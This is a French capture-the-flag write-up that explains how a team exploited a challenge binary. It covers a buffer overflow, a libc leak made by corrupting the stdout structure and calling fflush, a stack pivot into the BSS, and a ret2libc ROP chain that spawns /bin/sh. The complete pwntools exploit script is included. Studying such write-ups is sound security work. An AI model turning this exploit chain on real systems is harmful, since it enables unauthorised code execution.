# Writeup — Task

## Stratégie
- Trouver un overflow (simple).  
- Trouver un leak grâce à la fonction `fflush`.  
- ret2libc.

On ne connaît pas l'adresse de la base de la libc, donc on ne peut pas ROP facilement — il va donc falloir trouver un moyen de leak une adresse de la libc grâce à `fflush`.  
On va devoir réussir à modifier certains pointeurs de la structure `stdout` :

```py
_IO_read_end = adresse de la GOT
_IO_write_base = adresse de la GOT
_IO_write_ptr = adresse de la GOT + 16 # nombre de caractères à lire
```

Comment mettre `stdout` dans `rdi` :  
On s'aperçoit que dans la BSS il y a 3 pointeurs : `stdout`, `stdin`, `stderr`
```gdb
pwndbg> telescope 0x601018
00:0000│  0x601018 ◂— 0
04:0020│  0x601020 (stdout) —▸ 0x7ffff7dce760 (_IO_2_1_stdout_) ◂— 0xfbad2087
05:0028│  0x601028 ◂— 0
06:0030│  0x601030 (stdin) —▸ 0x7ffff7dcda00 (_IO_2_1_stdin_) ◂— 0xfbad208b
07:0038│  0x601038 ◂— 0
08:0040│  0x601040 (stderr) —▸ 0x7ffff7dce680 (_IO_2_1_stderr_) ◂— 0xfbad2087
09:0048│  0x601048 ◂— 0
```

1) Écrire un `pop rdi; ret` à l'adresse `0x601018`.  
2) Écrire un gadget comme `pop r13; pop r14; pop r15; ret` à l'adresse `0x601028` qui va permettre d'ignorer `stdin`, 0, `stderr`.  
3) Ecrire un ROP chain à l'addresse `0x601048` pour leak une adresse de la libc.  
4) Stack pivot et ROP chain pour exécuter `/bin/sh`.

Pseudo-code : 
```py
payload = b"A" * (offset-8) + RBP + write(0x601018, "pop rdi") + write(0x601028, "pop r13; pop r14; pop r15; ret") + write(0x601048, "ROP") + leave_ret
avec RBP = (0x601018 - 8)
```

## Code de l'exploit
```py
from pwn import *

exe = ELF("./task_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.27.so")

context.binary = exe
context.log_level = "error"

pop_rdi_ret = 0x400763
ret = 0x40050e
mov_stdin_rdx = 0x4006ab
pop_rsi_pop_r15 = 0x0000000000400761  #: pop rsi ; pop r15 ; ret
fgets_plt = exe.plt['fgets']
pop_r13_pop_r14_pop_r15_ret = 0x000000000040075e  #: pop r13 ; pop r14 ; pop r15 ; ret
pop_rbp_ret = 0x00000000004005b8  #: pop rbp ; ret
leave_ret = 0x00000000004006d8  # leave ; ret
fflush_plt = exe.plt['fflush']
got_addr = 0x600fd8

# Construction simulée de la structure stdout que l'on injectera (8-byte entries)
stdout_struct = flat([
    0x00000000fbad2087,
    0,
    got_addr,
    0,
    got_addr,
    got_addr + 8,
])
   
def fgets_func(address, size):
    # prépare un gadget qui positionne les registres puis appelle fgets
    payload = flat([
            mov_stdin_rdx,
            pop_rdi_ret,
            address,
            pop_rsi_pop_r15,
            size,
            0,
            fgets_plt,
    ])
    return payload

p = remote("15.237.107.187", 1237)

# pivot de pile vers BSS en écrivant RBP et la chaîne ROP
payload = flat({
    56-8: 0x601018-8,  # RBP
    56: [
        fgets_func(0x601018, 8),      # écrire pop rdi à 0x601018
        fgets_func(0x601028, 8),      # écrire pop r13;pop r14;pop r15;ret à 0x601028
        fgets_func(0x601048, 0x500),  # écrire la ROP à 0x601048 (grosse taille)
        leave_ret,
    ] 
})

p.sendline(payload)
# on envoie les 7 premiers octets des gadgets (pour contournement d'un filtre ?)
p.send(p64(pop_rdi_ret)[:7])
p.send(p64(pop_r13_pop_r14_pop_r15_ret)[:7])

payload2 = flat([
    mov_stdin_rdx,
    pop_rsi_pop_r15,
    0x1000,
    0,
    fgets_plt,   
    fgets_func(0x601048, 0x1000),
    pop_rbp_ret,
    0x601018 - 8,
    leave_ret,
])

p.sendline(p64(ret) * 80 + payload2)
p.sendline(stdout_struct)  # on modifie la structure stdout
p.sendline(p64(ret) * 50 + p64(fflush_plt) + fgets_func(0x601500, 0x1000) +  p64(pop_rbp_ret) + p64(0x601500 - 8) + p64(leave_ret) )

leak = u64(p.recv()[:8])
base_libc = leak - libc.symbols['fgets']

print("[+] Base libc", hex(base_libc))
libc.address = base_libc
system_libc = libc.symbols['system']
bin_sh = next(libc.search(b"/bin/sh")) 

rop = ROP(libc)
rop.call(system_libc, [bin_sh])
p.sendline(rop.chain())

p.interactive()
```

## Problèmes rencontrés
Lorsqu'on fait un stack pivot dans la BSS et qu'on appelle la fonction `fgets`, cette fonction écrit des valeurs dans notre nouvelle pile : il faut faire attention à ce que ça n'écrase pas nos pointeurs `stdin`, `stderr` et `stdout`. Il est donc nécessaire d'ajouter des `ret` pour aligner/consommer les valeurs et éviter d'écraser ces pointeurs.

## Contributeurs
Il a fallu trois personnes pour venir à bout de ce challenge de « lycéens » :  
- HeaZzy  
- Skav  
- CitronJaune
